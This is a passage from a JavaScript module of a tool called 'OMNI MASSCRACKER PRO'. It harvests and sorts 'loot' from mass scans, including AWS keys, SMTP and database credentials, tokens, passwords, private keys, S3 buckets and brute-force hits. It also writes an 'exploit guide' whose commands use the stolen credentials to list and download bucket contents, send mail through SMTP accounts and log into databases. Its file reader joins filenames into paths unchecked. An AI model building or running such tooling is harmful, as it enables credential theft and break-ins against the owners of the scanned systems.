    job.results.db.items = lines.slice(0, 200).map(l => ({ type: 'db', raw: l.trim() }));
    job.results.db.count = lines.length;
  }

  _parseTokens(W, job) {
    const lines = this._readLines(`${W}/tokens_raw.txt`);
    const items = [];
    for (const l of lines) {
      const isJWT = l.match(/eyJ[A-Za-z0-9_-]*\.eyJ[A-Za-z0-9_-]*/);
      const isAPI = l.match(/api_key|apikey|token|bearer|access_token|refresh_token|secret_key/i);
      if (isJWT) items.push({ type: 'jwt', raw: l.trim() });
      else if (isAPI) items.push({ type: 'token', raw: l.trim() });
    }
    job.results.tokens.count = items.length;
    job.results.tokens.items = items.slice(0, 200);
  }

  _parseCloud(W, job) {
    const lines = this._readLines(`${W}/cloud_raw.txt`);
    const items = [];
    for (const l of lines) {
      const m = l.match(/s3:\/\/([^\/]+)|([a-z0-9-]+)\.s3\.amazonaws\.com/i);
      if (m) items.push({ type: 's3_bucket', bucket: (m[1] || m[2] || 'unknown').trim(), raw: l.trim() });
    }
    job.results.cloud.count = items.length;
    job.results.cloud.items = items.slice(0, 200);
  }

  _parseTrufflehog(W, job) {
    const items = [];
    try {
      const lines = this._readLines(`${W}/trufflehog_raw.jsonl`);
      for (const line of lines) {
        try {
          const j = JSON.parse(line);
          if (j.SourceMetadata?.Data?.Filesystem?.file) {
            items.push({
              type: 'trufflehog',
              detector: j.DetectorName || 'unknown',
              file: j.SourceMetadata.Data.Filesystem.file,
              raw: (j.Raw || '').slice(0, 80),
              verified: j.Verified || false
            });
          }
        } catch {}
      }
    } catch {}
    job.results.secrets.count = items.length;
    job.results.secrets.items = items.slice(0, 200);
  }

  _buildLootFile(W, job) {
    // Crée un JSON propre de loot structuré
    const loot = {
      aws: job.results.aws,
      smtp: job.results.smtp,
      db: job.results.db,
      tokens: job.results.tokens,
      cloud: job.results.cloud,
      secrets: job.results.secrets,
      passwords: job.results.passwords,
      emails: job.results.emails,
      privateKeys: job.results.privateKeys,
      bruteForce: job.results.bruteForce || { count: 0, items: [] },
      correlation: job.results.correlation || { emailPasswordPairs: 0, highValueSecrets: 0 },
      cloudValidation: job.results.cloudValidation || { total: 0 },
      elite: job.results.elite || {},
      summary: {
        totalTargets: job.results.recon.totalTargets,
        totalLive: job.results.probe.liveCount,
        totalVulns: job.results.vulns.allVulns || 0,
        totalCritical: job.results.vulns.critical || 0,
        totalLoot: (job.results.aws.count + job.results.smtp.count + job.results.secrets.count + job.results.tokens.count + job.results.passwords.count + job.results.emails.count + job.results.db.count),
      }
    };
    fs.writeFileSync(path.join(W, 'loot_structured.json'), JSON.stringify(loot, null, 2));
  }

  _buildExploitFile(W, job) {
    // Guide d'exploitation auto-généré
    const guides = [];
    if (job.results.aws.count > 0) {
      guides.push({ category: 'AWS', severity: 'CRITICAL', guide: 'Configure: aws configure --profile target; aws s3 ls --profile target; aws iam get-user --profile target; aws sts get-caller-identity --profile target' });
    }
    if (job.results.cloud.count > 0) {
      guides.push({ category: 'S3', severity: 'HIGH', guide: 'Test buckets: aws s3 ls s3://BUCKET; aws s3 cp s3://BUCKET/ . --recursive; Check ACLs with s3cmd or aws s3api get-bucket-acl' });
    }
    if (job.results.smtp.count > 0) {
      guides.push({ category: 'SMTP', severity: 'HIGH', guide: 'Test avec swaks: swaks --to victim@example.com --from sender@example.com --server SMTP_HOST --auth-user USER --auth-password PASS' });
    }
    if (job.results.db.count > 0) {
      guides.push({ category: 'Database', severity: 'HIGH', guide: 'Test connexions avec les creds trouvés: mysql -h HOST -u USER -p | psql -h HOST -U USER' });
    }
    if ((job.results.vulns.critical || 0) > 0) {
      guides.push({ category: 'Vulns', severity: 'CRITICAL', guide: 'Relancer nuclei avec -id <template_id> pour exploit. Vérifier vulns avec sqlmap, exploit-db, ou searchsploit.' });
    }
    fs.writeFileSync(path.join(W, 'EXPLOIT_GUIDE.json'), JSON.stringify(guides, null, 2));
  }

  _readLines(file) {
    try { return fs.readFileSync(file, 'utf8').split('\n').filter(l => l.trim()); } catch { return []; }
  }

  _smartCount(file) {
    const lines = this._readLines(file);
    return lines.length;
  }

  _parseFindingsForChains(vulns) {
    const findings = [];
    const seen = new Set();
    for (const v of vulns) {
      if (!v.type || v.type === 'unknown') continue;
      const key = `${v.type}:${v.endpoint}`;
      if (seen.has(key)) continue;
      seen.add(key);
      findings.push({
        id: `vuln_${findings.length}`,
        type: v.type,
        title: `${v.type} on ${v.endpoint}`,
        detail: v.raw.substring(0, 150),
        severity: v.severity || 'medium',
        endpoint: v.endpoint
      });
    }
    return findings;
  }

  _inferRegion(line) {
    const regions = ['us-east-1','us-east-2','us-west-1','us-west-2','eu-west-1','eu-west-2','eu-central-1','ap-southeast-1','ap-northeast-1'];
    for (const r of regions) if (line.includes(r)) return r;
    return 'unknown';
  }

  _generateReport(job) {
    const r = job.results;
    const elapsed = job.endTime ? Math.floor((job.endTime - job.startTime) / 1000) : 0;
    const timeStr = elapsed > 60 ? `${Math.floor(elapsed/60)}m${elapsed%60}s` : `${elapsed}s`;
    return [
      '╔═════════════════════════════════════════════�����════╗',
      '║  ☢️  OMNI MASSCRACKER PRO v6.0 INTELLIGENCE    ║',
      '╚══════════════════════════════════════════════════╝',
      '',
      `📅 Date: ${new Date().toISOString()}`,
      `⏱️  Total Time: ${timeStr}`,
      `🆔 Job ID: ${job.id}`,
      '',
      '═══ RECON ═══',
      `🎯 Targets: ${r.recon.totalTargets || 0}`,
      `📡 Subdomains: ${r.recon.totalSubs || 0}`,
      `🟢 Live: ${r.probe.liveCount || 0}`,
      '',
      '═══ VULNERABILITIES ═══',
      `🚨 Vulns: ${r.vulns.allVulns || 0}`,
      `🔴 Critical: ${r.vulns.critical || 0}`,
      '',
      '═══ LOOT ═══',
      `🔑 AWS Keys: ${r.aws.count}`,
      `📧 SMTP Creds: ${r.smtp.count}`,
      `🗄️  DB Creds: ${r.db.count}`,
      `🐷 Secrets: ${r.secrets.count}`,
      `🎫 Tokens: ${r.tokens.count}`,
      `🔐 Passwords: ${r.passwords.count}`,
      `📧 Emails: ${r.emails.count}`,
      `☁️  Cloud Buckets: ${r.cloud.count}`,
      `🔒 Private Keys: ${r.privateKeys.count}`,
      `🔨 Brute-Force Hits: ${(r.bruteForce||{}).count || 0}`,
      `🔗 Correlated Pairs: ${(r.correlation||{}).emailPasswordPairs || 0}`,
      `☁️  Valid Cloud Keys: ${(r.cloudValidation||{}).total || 0}`,
      '',
      '═══ FILES ═══',
      `loot_structured.json - Résultats JSON structurés`,
      `EXPLOIT_GUIDE.json - Guide d'exploitation généré`,
      '',
      `📦 Archive: ${r.archive || 'N/A'}`
    ].join('\n');
  }

  // === API GETTERS ===

  getJob(jobId) { return this.jobs.get(jobId) || null; }

  getJobResults(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return null;
    return { id: job.id, status: job.status, startTime: job.startTime, endTime: job.endTime, results: job.results, error: job.error, elapsed: job.endTime ? job.endTime - job.startTime : Date.now() - job.startTime };
  }

  getJobLogs(jobId, limit = 100) {
    const job = this.jobs.get(jobId);
    if (!job) return [];
    return job.logs.slice(-limit);
  }

  listJobs() {
    return Array.from(this.jobs.values()).map(j => ({
      id: j.id, status: j.status, startTime: j.startTime, endTime: j.endTime,
      totalTargets: j.results.recon.totalTargets, totalLive: j.results.probe.liveCount,
      awsCount: j.results.aws.count, smtpCount: j.results.smtp.count,
      secretsCount: j.results.secrets.count, elapsed: j.endTime ? j.endTime - j.startTime : Date.now() - j.startTime
    }));
  }

  getTriageReport(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return null;
    const triageJson = path.join(job.workDir, 'sorted', 'TRIAGE_REPORT.json');
    const triageMd = path.join(job.workDir, 'sorted', 'TRIAGE_REPORT.md');
    if (fs.existsSync(triageJson)) {
      try { return JSON.parse(fs.readFileSync(triageJson, 'utf8')); } catch (e) { return null; }
    }
    return null;
  }

  getLootFiles(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return [];
    const W = job.workDir;
    const files = [
      { name: 'loot_structured.json', path: path.join(W, 'loot_structured.json'), type: 'json', label: 'Structured Loot' },
      { name: 'EXPLOIT_GUIDE.json', path: path.join(W, 'EXPLOIT_GUIDE.json'), type: 'json', label: 'Exploit Guide' },
      { name: 'aws_raw.txt', path: path.join(W, 'aws_raw.txt'), type: 'aws', label: 'AWS Keys Raw' },
      { name: 'smtp_raw.txt', path: path.join(W, 'smtp_raw.txt'), type: 'smtp', label: 'SMTP Raw' },
      { name: 'db_raw.txt', path: path.join(W, 'db_raw.txt'), type: 'db', label: 'DB Creds Raw' },
      { name: 'cloud_raw.txt', path: path.join(W, 'cloud_raw.txt'), type: 'cloud', label: 'Cloud Buckets Raw' },
      { name: 'loot_passwords.txt', path: path.join(W, 'loot_passwords.txt'), type: 'passwords', label: 'Passwords' },
      { name: 'loot_emails.txt', path: path.join(W, 'loot_emails.txt'), type: 'emails', label: 'Emails' },
      { name: 'loot_private_keys.txt', path: path.join(W, 'loot_private_keys.txt'), type: 'keys', label: 'Private Keys' },
      { name: 'all_vulns.txt', path: path.join(W, 'all_vulns.txt'), type: 'vulns', label: 'Vulns' },
      { name: 'live_full.txt', path: path.join(W, 'live_full.txt'), type: 'probe', label: 'Live HTTPX' },
      { name: 'results.json', path: path.join(W, 'results.json'), type: 'json', label: 'Full Results' },
      { name: 'REPORT.txt', path: path.join(W, 'REPORT.txt'), type: 'report', label: 'Text Report' },
      { name: 'sorted/TRIAGE_REPORT.json', path: path.join(W, 'sorted', 'TRIAGE_REPORT.json'), type: 'json', label: 'Triage JSON' },
      { name: 'sorted/TRIAGE_REPORT.md', path: path.join(W, 'sorted', 'TRIAGE_REPORT.md'), type: 'markdown', label: 'Triage Report' },
    ];
    return files.filter(f => fs.existsSync(f.path)).map(f => ({
      ...f,
      size: fs.statSync(f.path).size,
      lineCount: this._quickCount(f.path)
    }));
  }

  _quickCount(file) {
    try { return fs.readFileSync(file, 'utf8').split('\n').filter(l => l.trim()).length; } catch { return 0; }
  }

  getCrackResults(jobId) {
    const job = this.jobs.get(jobId);
    if (!job) return null;
    const W = job.workDir;
    const crackData = {
      passwords: { count: job.results.passwords.count || 0, file: path.join(W, 'loot_passwords.txt') },
      emails: { count: job.results.emails.count || 0, file: path.join(W, 'loot_emails.txt') },
      hashes: { count: job.results.privateKeys.count || 0, file: path.join(W, 'loot_private_keys.txt') },
      triage: job.results.triage ? { total: job.results.triage.total, categories: Object.keys(job.results.triage.categories || {}).filter(k => job.results.triage.categories[k].count > 0).map(k => ({ name: k, label: job.results.triage.categories[k].label, count: job.results.triage.categories[k].count })) } : null
    };
    crackData.totalCrackable = crackData.passwords.count + crackData.hashes.count + (crackData.triage?.total || 0);
    return crackData;
  }

  _cleanupStaleJobs() {
    const now = Date.now();
    let removed = 0;
    for (const [id, job] of this.jobs.entries()) {
      const age = now - (job.startTime || now);
      if (age > this.jobTTL) {
        this.jobs.delete(id);
        removed++;
      }
    }
    if (removed > 0) {
      console.log(`[MassCrackerPro] Cleaned ${removed} stale job(s) (TTL: ${this.jobTTL}ms)`);
    }
  }

  readFile(jobId, filename) {
    const job = this.jobs.get(jobId);
    if (!job) return null;
    const p = path.join(job.workDir, filename);
    if (!fs.existsSync(p)) return null;
    return fs.readFileSync(p, 'utf8');
  }
}

module.exports = MassCrackerPro;





